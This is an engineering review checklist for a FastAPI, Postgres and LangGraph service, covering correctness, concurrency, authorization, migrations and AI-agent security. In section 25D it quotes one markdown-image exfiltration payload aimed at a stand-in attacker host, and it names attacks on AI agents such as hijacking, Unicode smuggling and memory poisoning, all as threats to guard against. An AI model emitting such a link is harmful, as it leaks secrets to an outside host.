# Review checklist

Reviewer-answered (R) and test-covered (T) items from the ship checklist v1.3, by section. `gate scope <task>` picks the sections whose tags match the change; sections tagged `always` run on every standard and critical task. Each section names the reviewer agent that owns its R items. T items are for the contract critic: a T item that applies to the change and has no acceptance criterion is a missing criterion. "Critical tier" marks sections the ship checklist requires on critical tasks; `gate scope` still picks them by tag on any task, and the reviewer covers every section it is given.

Codes: R needs reviewer evidence; T needs a named test; G is a gate or tool check; H is the user's sign-off. Items here carry R or T, sometimes with others.

## 0. Scope and intent

Tags: always. Reviewer: spec-reviewer.

- 0.1 [G/T] Every acceptance criterion in the contract is implemented
- 0.2 [G/R] Nothing outside the contract changed (no scope creep)
- 0.3 [R] Non-goals respected
- 0.4 [R/H] Behaviour changes for existing users identified and intended
- 0.5 [R] Assumptions listed and either confirmed or flagged
- 0.6 [R] No unrelated refactors mixed into the change

## 1. Correctness and logic

Tags: always. Reviewer: checklist-reviewer.

- 1.1 [T] Empty, null, missing inputs handled
- 1.2 [T] Boundary values (0, 1, max, max+1, negative)
- 1.3 [T] Off-by-one in ranges, pagination, slicing
- 1.4 [T] Unicode, RTL/Arabic text, emoji, very long strings
- 1.5 [T] Time: timezone-aware, UTC storage, DST, date boundaries, clock skew
- 1.6 [T] Money and precision: Decimal, rounding mode, currency
- 1.7 [R] Ordering assumptions explicit (`order_by` on every user-visible list)
- 1.8 [T] Error paths return correct result and status, no partial success masquerading as success
- 1.9 [R] Defaults sensible and explicit
- 1.10 [T] Invariants stated in the contract hold under random inputs
- 1.11 [G/R] No dead branches, unreachable code, leftover TODO/debug code
- 1.12 [G/R] Equality, hashing and comparison semantics correct for new types
- 1.13 [T] Text normalised before compare, search and uniqueness (Unicode NFC/NFKC; Arabic alef/hamza variants, diacritics, Arabic-Indic digits)
- 1.14 [R] Locale business rules where relevant (Asia/Riyadh time zone, Fri–Sat weekend, Hijri dates in UI)
- 1.15 [G/R] Float vs Decimal comparisons; ID and integer exhaustion (BigAutoField for growing tables)
- 1.16 [T] PATCH semantics: omitted field ≠ null; partial updates don't clobber other fields
- 1.17 [R] 64-bit IDs and large numbers sent to JS clients as strings (JS loses precision above 2^53)

## 2. Concurrency and races

Tags: db, api, async. Reviewer: checklist-reviewer.

- 2.1 [T/R] **What if this runs twice simultaneously?** Answered for every write path
- 2.2 [T/R] No check-then-act races (SELECT-then-INSERT; read-modify-write)
- 2.3 [R] Counters and balances use atomic updates (`update(M).values(n=M.n + 1)`), never read-then-write in Python
- 2.4 [G/R] Uniqueness guaranteed by DB constraint, not app checks
- 2.5 [R] Row locks scoped minimally; consistent lock ordering (no deadlocks)
- 2.6 [T] Optimistic concurrency (version field / conditional update) where users edit the same record
- 2.7 [T] Double-submit from UI or clients handled (idempotency key or dedupe)
- 2.8 [G/R] Shared mutable state: module globals, in-process caches or counters (wrong with multiple Uvicorn workers), and **one AsyncSession never shared across concurrent tasks** (`asyncio.gather`)
- 2.9 [R] Parallel background tasks (Celery/arq/Taskiq) on the same entity serialised or safe
- 2.10 [R] Isolation-level assumptions documented (Postgres default READ COMMITTED)

## 3. Failure and partial execution

Tags: db, integration, async, ai. Reviewer: checklist-reviewer.

- 3.1 [T] **External call succeeds, DB write fails** (and the reverse): outcome defined
- 3.2 [G/R] No external calls (HTTP, LLM, email, queue) inside DB transactions
- 3.3 [R] Side effects dispatched only **after** commit (outbox table, or explicit post-commit dispatch), never inside the transaction
- 3.4 [T/R] Multi-step flows resumable or compensated after a crash mid-way
- 3.5 [T] Partial batch failure: per-item outcomes recorded, no all-or-nothing surprise
- 3.7 [G/R] Failures surface as errors; nothing swallowed (no bare/broad except, no silent fallback)
- 3.8 [R] User-facing error message is actionable and leaks no internals
- 3.9 [T/R] Cleanup on failure (temp files, locks, reservations released)

## 4. Idempotency and retries

Tags: api, async, integration. Reviewer: checklist-reviewer.

- 4.1 [T] **Is it idempotent? Will retries duplicate?** Answered for each write and task
- 4.2 [T] Idempotency keys on create/payment-like endpoints; stored with TTL
- 4.3 [T] At-least-once consumers dedupe (message ID / natural key)
- 4.4 [R] Retries only on retryable errors (5xx, 429, timeouts), never on 4xx validation
- 4.5 [R] Exponential backoff with jitter; max attempts; total deadline
- 4.6 [R] Retry-After honoured
- 4.7 [T/R] Poison messages go to a dead-letter path, not an infinite loop
- 4.8 [T] Webhooks: replay window and duplicate deliveries handled

## 5. Data integrity and modelling

Tags: db. Reviewer: checklist-reviewer.

- 5.1 [G/R] **DB-level constraints** for every business rule that must always hold (NOT NULL, UNIQUE, CHECK, FK)
- 5.2 [R/H] FK `on_delete` chosen deliberately (no accidental CASCADE wipes)
- 5.3 [R] Unique constraints account for soft delete (partial unique index)
- 5.4 [R] Case-insensitive uniqueness where users expect it (emails, slugs)
- 5.5 [R] Nullable vs empty-string semantics consistent
- 5.6 [R] Enum/choices changes are backward compatible with stored data
- 5.7 [R] Validation at the boundary (Pydantic request models) **and** invariants in the DB
- 5.8 [R] Denormalised or cached copies have a sync/repair path
- 5.9 [T] Audit trail for sensitive mutations (who, what, when, before/after)
- 5.10 [R/H] Deletion semantics defined (hard, soft, anonymise) and consistent across relations
- 5.11 [G/R] Core/bulk `update()`/`delete()` statements and raw SQL skip ORM events, `@validates` and session hooks (audit, cache invalidation). Required side effects still happen
- 5.12 [R] No hidden business logic in SQLAlchemy events (`event.listen`), or documented and tested
- 5.13 [R] Externally exposed IDs are non-enumerable (UUID/opaque)
- 5.14 [T] JSONB contents validated by Pydantic models on write and read; old shapes still parse
- 5.15 [T] Soft-delete / global filters (`with_loader_criteria`, `do_orm_execute`) can't be bypassed by Core queries, joins or relationship loads

## 6. Database performance and transactions

Tags: db. Reviewer: checklist-reviewer.

- 6.1 [G/T] **No N+1**: relationships default to `lazy="raise"` / `raiseload("*")` with explicit `selectinload`/`joinedload`; query-count assertions in tests. Async still hides per-row `await` loops
- 6.2 [R] **Indexes** for every new filter, sort and join; composite order matches query; tenant_id leading where scoped
- 6.3 [R] EXPLAIN ANALYZE on hot or complex queries with realistic data volume
- 6.4 [R] **Transaction scope** minimal: session-per-request dependency; no awaiting external calls while a transaction is open ("idle in transaction"); `expire_on_commit=False` understood
- 6.5 [G/R] No unbounded queries: pagination or limit on every list
- 6.6 [R] Bulk operations use bulk_create/update or batching
- 6.7 [R] Avoid COUNT(*) on large tables in request paths
- 6.9 [R] Pool sizing: `pool_size + max_overflow` × processes ≤ DB/pgbouncer limits; `pool_pre_ping`; asyncpg behind pgbouncer transaction mode needs the prepared-statement cache disabled, or PgBouncer ≥1.21 with `max_prepared_statements` ⚑
- 6.10 [R/E] pgvector: index type and params chosen, filtered search plan verified (pre-filter vs post-filter)
- 6.11 [R] Large payloads (JSON, text, embeddings) not loaded when unused (`only`/`defer`)
- 6.12 [R] Read-replica lag: read-your-own-writes paths go to the primary
- 6.13 [T] Cursor/keyset pagination has a unique tiebreaker; no skips or duplicates under concurrent inserts
- 6.15 [R] Growth projected for append-only tables (audit, chat history, traces); retention or partitioning planned
- 6.16 [R] Async engine/session lifecycle: engine created once in lifespan; sessions closed on all paths (including exceptions and cancelled requests)

## 7. Authorization and multi-tenancy

Tags: api, db, async, ai, rag. Reviewer: checklist-reviewer. Critical tier.

- 7.2 [T] **Server-side object-level check** on every read/write by ID (no IDOR)
- 7.3 [G/T] **tenant_id in every query**: Postgres RLS (`SET LOCAL app.tenant_id` per transaction) or a global SQLAlchemy criteria that also covers Core queries
- 7.4 [T] Bulk and list endpoints check every object, not just the first
- 7.5 [T] IDs in request bodies (not just paths) validated against the caller's tenant before use
- 7.6 [T] Background jobs carry and enforce tenant context; never trust task args blindly
- 7.7 [T/R] Caches, file storage paths, search and vector indexes partitioned by tenant
- 7.8 [T] Role changes take effect immediately (no stale permission caches)
- 7.9 [R/H] Admin/staff paths (and any admin UI such as SQLAdmin) separately protected and audited
- 7.10 [T] Exports, reports and webhooks can't leak other tenants' data
- 7.11 [R] Logs, metrics and traces don't mix tenant data in user-visible places
- 7.12 [G/R] Field-level exposure: `response_model` on every route; separate Create/Update/Read schemas; never return ORM objects directly
- 7.13 [T] Function-level authz (OWASP API5): normal users can't call admin operations; role-assignment endpoints can't self-escalate
- 7.14 [T/R] Non-route surfaces enforce authz too: WebSocket routes (dependencies behave differently), SSE streams, admin UIs, CLI scripts, user-triggered background tasks
- 7.15 [T] Multi-tenant users: active-tenant context can't be spoofed (e.g. via header)
- 7.16 [T] Membership lifecycle: revoked or expired invites fail; removed members lose access immediately, including open sessions and streams
- 7.17 [T/H] Tenant offboarding: export and deletion cover DB, files, vector index, caches; backup policy stated

## 8. Authentication and sessions

Tags: auth. Reviewer: checklist-reviewer. Critical tier.

- 8.1 [T] **Token verified**: signature, `iss`, `aud`, algorithm pinned (no `none`/alg confusion)
- 8.2 [T] **Expiry** (`exp`/`nbf`) enforced with small clock-skew allowance
- 8.3 [T] Refresh token rotation, reuse detection, revocation on logout or password change
- 8.4 [T] OIDC/SSO: `state` and `nonce` validated, redirect URIs allow-listed
- 8.5 [G/T] Cookies: Secure, HttpOnly, SameSite. **FastAPI has no built-in CSRF**: cookie-auth endpoints need explicit CSRF protection
- 8.6 [R] Passwords: vetted Argon2/bcrypt library (e.g. pwdlib ⚑), no custom crypto; breach and length policy
- 8.7 [T] Brute-force protection on login, OTP and reset
- 8.8 [R] Account enumeration avoided (uniform responses and timing on login/reset)
- 8.9 [R/H] Service-to-service auth (no shared static keys in code; scoped credentials)
- 8.10 [T] Session fixation prevented: session IDs rotated on login (if server sessions are used)
- 8.11 [T] Password-reset and email-change tokens single-use and short-lived; email change re-verified; other sessions invalidated
- 8.12 [R] API keys hashed at rest, scoped, expiring, rotatable, last-used tracked

## 9. Input handling and injection

Tags: api, integration, ai. Reviewer: checklist-reviewer.

- 9.1 [G/R] All input parsed through Pydantic models; no raw `await request.json()` / `Request` body handling that bypasses validation
- 9.2 [R] Mass assignment prevented: `extra="forbid"` on input models; separate Create/Update schemas; no `**payload.model_dump()` into ORM without an allow-list
- 9.5 [G/T] Path traversal on file paths
- 9.6 [T] **SSRF** on any user-supplied URL (allow-list, block internal IPs, re-check after redirects)
- 9.7 [T] File uploads: type sniffing, size limits, storage outside webroot, malware scan if needed
- 9.9 [R] ReDoS-prone regexes on user input
- 9.10 [T/R] Output encoding / XSS (templates, rich text, markdown rendering)
- 9.11 [T] Open redirects
- 9.13 [T/R] Document parsing is an attack surface: XXE (defusedxml), zip/decompression bombs, malicious PDFs; parser timeouts and memory limits; parsing in an isolated worker
- 9.14 [T] CSV/formula injection in exports (`=`, `+`, `-`, `@` prefixes escaped)
- 9.15 [R] Log injection (newlines/control characters from user input)
- 9.16 [R] Outbound email/notifications: header injection, sender domain auth (SPF/DKIM), link validation
- 9.17 [T] Business-logic abuse: negative/zero quantities, skipping workflow steps, replaying credits or discounts

## 10. Rate limiting, quotas and abuse

Tags: api, ai, integration. Reviewer: checklist-reviewer.

- 10.1 [T] Throttles per user, tenant and IP (slowapi/gateway, shared Redis store, not per-process memory); stricter on expensive routes
- 10.2 [T] **LLM API rate limits handled**: 429 backoff, Retry-After, queueing, concurrency caps
- 10.3 [T] Per-tenant LLM token/cost budgets enforced **before** the call
- 10.4 [R] Outbound third-party limits respected (client-side limiter)
- 10.5 [R] Fan-out concurrency caps (`asyncio.Semaphore` around `gather`, task-queue concurrency)
- 10.6 [T] Pagination max page size capped
- 10.7 [R/H] Abuse paths (signup spam, invite spam, export scraping) considered
- 10.8 [G/R] Separate provider API keys and quotas per environment, so staging can't exhaust production

## 11. State machines and workflows

Tags: db, async, langgraph. Reviewer: checklist-reviewer.

- 11.1 [R] States and transitions explicit (enum + transition table), not scattered ifs
- 11.2 [T] **Illegal transitions impossible**: guarded in code **and** atomic conditional UPDATE (`WHERE state = 'from'`)
- 11.3 [T] Concurrent transitions on the same record safe
- 11.4 [T] Terminal states final; no resurrection
- 11.5 [T/R] Stuck states detected (timeouts, sweeper job, alert)
- 11.6 [T] Transition history audited
- 11.7 [T] Side effects tied to transitions are idempotent

## 12. Background jobs and messaging

Tags: async. Reviewer: checklist-reviewer.

- 12.1 [R] Tasks take IDs, not ORM objects or large payloads
- 12.2 [R] `acks_late` + idempotent tasks; visibility timeout > max task time
- 12.4 [R] Tasks enqueued only after the DB commit that they depend on
- 12.5 [R] Scheduled jobs: no overlap (lock), no duplicates across beat instances
- 12.6 [R] Queue routing and priority sensible; long jobs off the default queue
- 12.7 [R/H] Task signature changes compatible with in-flight messages during deploy
- 12.8 [R] Job lag, failure rate and DLQ depth monitored
- 12.9 [T] Chords/groups: partial failure behaviour defined
- 12.10 [T] Tests don't mask production behaviour: post-commit dispatch exercised with real commits; task queue not only run eagerly (argument serialisation tested)
- 12.11 [R] Graceful shutdown: SIGTERM handled, warm shutdown, in-flight tasks re-queued safely
- 12.12 [R] FastAPI `BackgroundTasks` (in-process, lost on crash or restart) used only for best-effort work; anything that must happen goes through a durable queue

## 13. External integrations

Tags: integration. Reviewer: checklist-reviewer.

- 13.2 [R] Circuit breaker / fallback for critical dependencies
- 13.3 [T] Webhook signatures verified (constant-time compare)
- 13.4 [T] Third-party schema changes tolerated (unknown fields, missing optional fields)
- 13.5 [G/R] Sandbox vs production credentials separated; no prod keys in dev
- 13.6 [T] Integration contract tests or recorded fixtures
- 13.7 [R] Rate limits and quotas of the provider documented and respected
- 13.8 [T] Third-party API responses treated as untrusted input: schema, size and content validated (OWASP API10)
- 13.9 [R] Service egress restricted to the destinations it needs
- 13.10 [R] HTTP and LLM clients created once (lifespan) and reused, not per request (connection-pool exhaustion)

## 14. Caching

Tags: cache. Reviewer: checklist-reviewer.

- 14.1 [T] Cache keys include tenant, user and permission scope where relevant
- 14.2 [T] Invalidation on every write path that affects cached data
- 14.3 [R] Stampede protection on hot keys
- 14.4 [R] TTLs explicit; staleness tolerance stated
- 14.5 [T] Cache failure degrades to source, doesn't fail requests
- 14.6 [R] Serialisation versioning (old cached shapes after deploy)

## 15. Observability

Tags: api, async, ai. Reviewer: checklist-reviewer.

- 15.1 [G/R] **Silent failures detectable**: every catch logs or raises; error tracker captures it
- 15.2 [R] Structured logs with request_id, tenant_id, user_id, job_id
- 15.3 [G/R] No secrets, tokens or PII in logs
- 15.4 [R] Metrics for new critical paths (rate, errors, duration)
- 15.5 [R/H] Alerts for new failure modes with a runbook link
- 15.6 [R] Traces propagate across HTTP → task queue → LLM
- 15.7 [T] Audit log for security-relevant actions
- 15.8 [R] Health/readiness reflect real dependency state
- 15.9 [R] Dashboards updated for the feature
- 15.10 [R] Metric label cardinality bounded (no unbounded tenant/user IDs as labels)
- 15.11 [R] Telemetry and trace volume and cost controlled (sampling for Langfuse/OTel)
- 15.12 [R/H] SLO defined for the feature, with an error-budget alert

## 16. Deployment and migrations

Tags: migration, infra. Reviewer: checklist-reviewer. Critical tier.

- 16.1 [G/R] **Backward-compatible migration** (old code runs on new schema)
- 16.2 [G/R] No missing migrations, and autogenerate output **reviewed**: Alembic turns renames into drop+add (data loss) and misses some server defaults and enum changes
- 16.3 [G/R] **Table locks**: no long ACCESS EXCLUSIVE locks on big tables; `lock_timeout` set
- 16.4 [R] Indexes on large tables built concurrently (`postgresql_concurrently=True` inside `autocommit_block()`)
- 16.6 [R/H] Renames and drops done in multiple deploys (expand → migrate → contract)
- 16.7 [R] Backfills batched, outside the schema migration, resumable
- 16.8 [R] `downgrade()` implemented or forward-fix documented
- 16.10 [R] Feature flag default safe (off); kill switch exists
- 16.12 [R] Mixed-version period safe: API shapes, queued task signatures, cached shapes
- 16.13 [R] Deploy order specified (`alembic upgrade` before new app code, workers before web, as needed)
- 16.14 [G/R] Infra changes (Docker, IaC) reviewed; image pinned; no secrets in build args
- 16.15 [T/R] Migrations tested against production-like data (volume, nulls, dirty rows), e.g. an anonymised snapshot
- 16.16 [R] Every new feature flag has a removal ticket
- 16.17 [R] Config differences between staging and prod reviewed
- 16.19 [G/R] API inventory (OWASP API9): `/docs`, `/redoc`, `/openapi.json` disabled or protected in prod; no debug routes; old versions have a sunset date
- 16.20 [R/H] Backups and restore cover new tables and storage; restore drill is current

## 17. Architecture and design

Tags: always. Reviewer: checklist-reviewer.

- 17.1 [G/R] Logic in the **right layer**: routers thin, services own rules, repositories own queries, dependencies for cross-cutting concerns
- 17.3 [R] Reuses existing helpers; no duplicated logic
- 17.4 [R] Abstractions earn their keep (no speculative generality, thin wrappers)
- 17.5 [R] Domain language matches the glossary
- 17.7 [R] Significant decision recorded as an ADR
- 17.9 [R] Public interfaces minimal; internals not exported
- 17.10 [G/R] Types express invariants (no `Any`, no unnecessary Optional)

## 18. API contract

Tags: api. Reviewer: spec-reviewer.

- 18.1 [G/R] No breaking changes to existing clients (or versioned)
- 18.3 [T] Status codes correct (201/204/400/401/403/404/409/422/429)
- 18.4 [T] Consistent error format
- 18.5 [R] Pagination, filtering and sorting consistent with conventions
- 18.6 [R] Responses don't leak internal fields (IDs of other systems, flags)
- 18.7 [T] Timestamps ISO-8601 with timezone
- 18.8 [T] Idempotency-Key header supported where specified
- 18.10 [T] Streaming endpoints (SSE/WebSocket): auth, heartbeats, idle timeouts, per-user connection limits, disconnect handling
- 18.11 [G/T] Streaming responses: on FastAPI ≥0.118 a `yield` dependency's exit code runs after the response is sent (default `scope="request"`); use `Depends(scope="function")` where it must close earlier. Below 0.118, open DB sessions inside the stream generator ⚑

## 19. Security hygiene and supply chain

Tags: always. Reviewer: checklist-reviewer.

- 19.2 [G/R] New dependencies justified, maintained, licence-compatible, not typosquats
- 19.5 [G/T] `debug=False`, no tracebacks in responses; security headers middleware (FastAPI adds none); CORS explicit origins (never `*` with credentials); TrustedHostMiddleware
- 19.6 [G/R] `/security-review` run; `claude-security` "scan changes" on critical tier
- 19.7 [R/H] Least privilege for DB role, cloud IAM and API keys
- 19.8 [R] Secrets rotatable without a deploy; short-lived credentials preferred
- 19.9 [G/R] CI/CD integrity: actions pinned by SHA, least-privilege tokens, no secrets exposed to fork PRs

## 20. Privacy and compliance

Tags: db, ai, integration. Reviewer: checklist-reviewer. Critical tier.

- 20.1 [R] New personal data fields inventoried (what, why, where stored)
- 20.2 [R] Data minimisation: only collect and send what's needed
- 20.3 [T] Retention and deletion implemented (incl. backups, search and vector indexes, caches)
- 20.5 [R] Encryption in transit and at rest for sensitive data
- 20.6 [T] Access to sensitive data logged

## 21. Tests and verification

Tags: always. Reviewer: test-integrity-reviewer.

- 21.2 [T] Negative tests (denials, validation failures, error paths)
- 21.3 [T] Edge, concurrency and property tests where §1–§4 call for them
- 21.7 [R] Tests assert behaviour, not implementation; mocks only at boundaries
- 21.10 [T] Regression test for every bug fixed
- 21.14 [T] Migration round-trip tests (upgrade/downgrade on empty and seeded DB; pytest-alembic ⚑)
- 21.15 [T] Post-deploy smoke tests on staging and prod

## 22. Performance and capacity

Tags: api, db, ai. Reviewer: checklist-reviewer.

- 22.1 [T/R] Latency budget for hot paths met (p95) under realistic data
- 22.2 [R] Memory: no loading whole tables or files into memory; streaming for large outputs
- 22.3 [R] Payload sizes bounded (requests, responses, LLM context)
- 22.4 [R] Timeouts aligned across layers (client < proxy < server < DB)
- 22.5 [R/H] Capacity: expected load from design "numbers to check" verified
- 22.6 [R] Expensive work moved off the request path
- 22.7 [G/R] No blocking calls in `async def` (sync DB driver, `requests`, sync LLM SDKs, CPU-heavy work). Use async clients, `def` routes or `run_in_threadpool`; threadpool limit not exhausted

## 23. Resilience

Tags: integration, ai, async. Reviewer: checklist-reviewer.

- 23.1 [T] **Graceful degradation** when each dependency is down (DB read replica, cache, LLM, search)
- 23.2 [R] No retry storms (jitter, caps, circuit breaker)
- 23.3 [R] Backpressure: queues bounded, producers slowed or rejected
- 23.4 [R] Bulkheads: one tenant or feature can't exhaust shared pools
- 23.5 [R] Thundering herd on cache expiry or restarts avoided

## 24. Frontend

Tags: frontend. Reviewer: checklist-reviewer.

- 24.1 [T/R] Loading, empty, error and partial states for every view
- 24.2 [T] Optimistic updates roll back on failure
- 24.3 [G/R] Accessibility (WCAG AA): labels, focus, contrast, keyboard
- 24.4 [R] RTL/Arabic layout and i18n strings
- 24.5 [R] Tokens not in localStorage; XSS-safe rendering
- 24.6 [T] Client and server validation consistent

## 25. AI / LLM / agentic

Tags: ai, rag, langgraph. Reviewer: checklist-reviewer.

### 25A. Architecture and autonomy

- 25A.1 [R] Workflow vs agent justified (six-question test); simplest pattern that works
- 25A.2 [T/H] Autonomy level matches risk; consequential actions need HITL approval
- 25A.3 [R] Many readers, one writer: no parallel agents writing shared state
- 25A.4 [R] Clear stop conditions; no open-ended loops
- 25A.5 [T/R] Cascading failures: typed boundary contracts between agent steps with a `status` field; a test that invalid sub-agent output is rejected; one bad step can't silently propagate; blast radius bounded
- 25A.8 [T] Allowed control flow between agents and tools declared; a test that a transition outside it is refused (hijacking succeeds in most multi-agent setups without this)
- 25A.6 [R/H] Kill switch per agent or feature; monitoring for out-of-policy actions ("rogue agent")
- 25A.7 [R] Multi-agent: inter-agent messages schema-validated and authenticated; no privilege gained through another agent

### 25B. Reliability

- 25B.2 [T] Retries only on 429/5xx/timeouts, with jitter and a total deadline
- 25B.3 [T] `max_tokens` set; truncated (`stop_reason`) outputs handled
- 25B.4 [T] Streaming errors mid-response handled (partial output not saved as complete)
- 25B.5 [T] **Multi-provider failover tested** (not just configured)
- 25B.6 [T] **Graceful degradation if AI unavailable** (feature off, cached answer, clear message)
- 25B.7 [R] Model IDs pinned in config; deprecation path known
- 25B.8 [R] Circuit breaker on provider error spikes
- 25B.9 [T] Client disconnect cancels in-flight LLM/agent work (no orphaned spend)
- 25B.10 [T] Tokens counted before the call; context-overflow strategy explicit (truncate, summarise, reject)
- 25B.11 [T] Tool results size-capped before re-entering context
- 25B.12 [T] Loop detection (same tool + arguments repeated)
- 25B.13 [G/R] Silent provider changes: pinned model snapshots; scheduled canary evals on the production config

### 25C. Cost

- 25C.1 [G/T] **Cost and token logging on every LLM call** (tenant, feature, model, tokens, latency)
- 25C.2 [T] Per-tenant budget enforced before the call
- 25C.3 [G/T] Iteration caps: explicit `recursion_limit` (LangGraph's default is 10,007), max model and tool calls, max agent steps. Budget AC: `FakeLLM` never-terminating mode must stop at the cap with a typed status
- 25C.4 [R] Prompt-cache-friendly ordering (static first: tools → system → messages)
- 25C.5 [R] Model routing: cheapest adequate model per step
- 25C.6 [R] Runaway detection (alert on per-request token spikes)

### 25D. Security

- 25D.1 [G/R] **Untrusted content never interpolated into instructions** (user input, retrieved docs, DB text, tool results)
- 25D.2 [R/H] **Lethal trifecta** check: private data + untrusted content + egress never combined without a control
- 25D.3 [R/H] Tools least-privilege; per-user delegated identity; no service super-accounts
- 25D.4 [R] Model output treated as untrusted (never executed as SQL, shell or code, nor rendered unsafe, without validation)
- 25D.5 [T] **Input guardrails**: PII redaction before sending to providers (where policy requires)
- 25D.6 [T/E] **Output guardrails**: PII scan, system-prompt leak detection, policy filter
- 25D.8 [R/H] MCP servers authenticated, scoped, from trusted sources; tool descriptions reviewed. Servers we build: §25K
- 25D.10 [T] Tool-call arguments validated and authorised server-side with the **user's** identity, never the model's claims
- 25D.11 [R/H] Agent-generated code/commands run only in a sandbox, never on the host
- 25D.12 [T/E] Agent memory scoped per user/tenant (namespace from a server-derived principal); writes carry provenance, trust source and TTL; no LLM sanitiser trusted as the control; few memories retrieved per turn; poisoned-memory eval case; deletable on request
- 25D.13 [T] Semantic/LLM response caches scoped by tenant and permissions (no cross-tenant answer reuse)
- 25D.14 [R] System prompt assumed public: no secrets or security logic in prompts
- 25D.15 [T] Model output rendered safely: stored XSS; markdown image/link exfiltration (`![](https://attacker/?q=secret)`) blocked or proxied
- 25D.16 [G/R] MCP/tool definitions pinned: hash of name, description, input and output schemas and annotations; changes after approval detected ("rug pull")
- 25D.17 [R/H] Approval UX shows the actual action (parameters/diff), not the model's summary; approval fatigue considered
- 25D.18 [G/T] Invisible Unicode stripped at ingest and render: tag characters (U+E0000–E007F), variation selectors, zero-width characters (LLM01:2026 smuggling)
- 25D.19 [G/T] ANSI/OSC escape sequences (e.g. OSC-52 clipboard writes) stripped before terminal, log and CLI sinks (LLM10:2026)
- 25D.20 [T] Hidden context exposure (LLM08:2026): authorization still holds with the full system prompt and tool schemas disclosed

### 25E. Retrieval and grounding

- 25E.1 [T] **Tenant/ACL filter applied before vector search** (pre-filter, not post-filter)
- 25E.2 [E/T] **Citation verification after generation** (cited chunk actually supports the claim)
- 25E.6 [R] Embedding model and chunking version recorded; re-index path (blue/green)
- 25E.7 [T] Stale or deleted documents removed from the index
- 25E.8 [T] Ingestion: parse/OCR failures detected (not silently indexed as empty); superseded document versions retired; deduplication
- 25E.10 [T] Same embedding model and dimension for index and query; ingestion retries idempotent

### 25F. Structured outputs

- 25F.1 [T] Schema-validated (Pydantic) outputs
- 25F.2 [T] Semantic validation beyond shape (ranges, cross-field rules, IDs exist)
- 25F.3 [T] Bounded retry on validation failure, then a defined fallback
- 25F.4 [R] Deterministic settings for extraction and classification (low temperature, fixed seeds where supported)

### 25G. LangGraph

- 25G.2 [T/G] **Side effects before `interrupt()` are idempotent** (the node re-runs from the top). A subgraph interrupt re-runs the *parent* node; interrupts are matched by index; no `try` around `interrupt`
- 25G.3 [T] Reducers on keys written by parallel branches
- 25G.4 [G/R] `Send` fan-out sliced to a constant (no count cap exists; `max_concurrency` limits parallelism only)
- 25G.5 [T] `thread_id` scheme tenant-scoped; no cross-tenant thread access
- 25G.6 [T] Node rename or removal: a **golden-checkpoint fixture** from the last release resumes on the new graph (adding optional state fields is safe)
- 25G.7 [R] State size bounded (no unbounded message lists)
- 25G.8 [G/R] I/O nodes have timeouts (`TimeoutPolicy`, async-only and cooperative) and an `error_handler`; drain on SIGTERM (`RunControl.request_drain`) ⚑
- 25G.11 [G/T] `cache_policy` on a node that reads runtime context or tenant data has a tenant-aware `key_func` (the default key ignores context)
- 25G.12 [T] `RetryPolicy` retries 5xx but not 429 or OSError, and delivery is at-least-once: idempotency keys reused under fault injection; 429 handled explicitly
- 25G.13 [T] Concurrent requests on the same thread are locked or rejected (409); the Postgres saver has no per-thread run lock
- 25G.14 [T] Store namespaces start with a server-derived principal; prefix search can't reach another user's namespace

### 25H. Evals

- 25H.4 [R] Golden set versioned with the code
- 25H.5 [R] Online monitoring metrics defined for production
- 25H.12 [T] Fault behaviour covered with the fake kit: 429, 5xx, timeout, truncation, stream break, never-terminating model

### 25I. Observability and prompt management

- 25I.2 [T] Prompt version recorded on each trace
- 25I.3 [R] Prompts versioned (Langfuse or files), not scattered strings; changes go through evals
- 25I.4 [T] Inputs and outputs logged with PII redaction
- 25I.5 [R] User feedback captured and linked to traces

### 25J. Data governance

- 25J.4 [R/H] AI output disclosed as AI-generated, with sources, confidence/limitations, and a "decision support only" notice in safety-critical domains

## 25K. MCP servers

Tags: mcp. Reviewer: checklist-reviewer.

- 25K.2 [T] Token audience validated (`validate_token_resource=True`; off by default ⚑): wrong audience → 401, missing scope → 403, token in the query string rejected
- 25K.3 [G/T] Origin / DNS-rebinding protection explicit (`TransportSecuritySettings`; off by default on non-localhost binds ⚑): bad Origin → 403
- 25K.4 [T] `requestState` integrity-protected and bound to the principal: tampered, replayed and cross-user state rejected
- 25K.5 [T] Mutating tools idempotent (the protocol is stateless with no SSE resumption; broken streams are re-issued)
- 25K.6 [T] Tool annotations explicit; `outputSchema` declared and validated
- 25K.8 [T] Authorization-server issuer validated (RFC 9207 `iss`)
- 25K.9 [R] Client side: never auto-approve on annotations alone; tool definitions hash-pinned (25D.16)

## 26. Documentation and handoff

Tags: always. Reviewer: checklist-reviewer.

- 26.1 [R] README, runbook and env-var docs updated
- 26.2 [R] ADR for significant decisions
- 26.3 [R] Migration and deploy notes in the PR
- 26.6 [R] Escaped-bug lessons filed (`/staff:learn`)

## 27. Release

Tags: always. Reviewer: checklist-reviewer.

- 27.1 [R/H] Feature flag and rollout plan (percentage / tenant cohorts)
- 27.2 [R] Monitoring and alerts live **before** rollout
- 27.5 [R] Post-release verification steps defined (smoke tests, dashboards to watch)
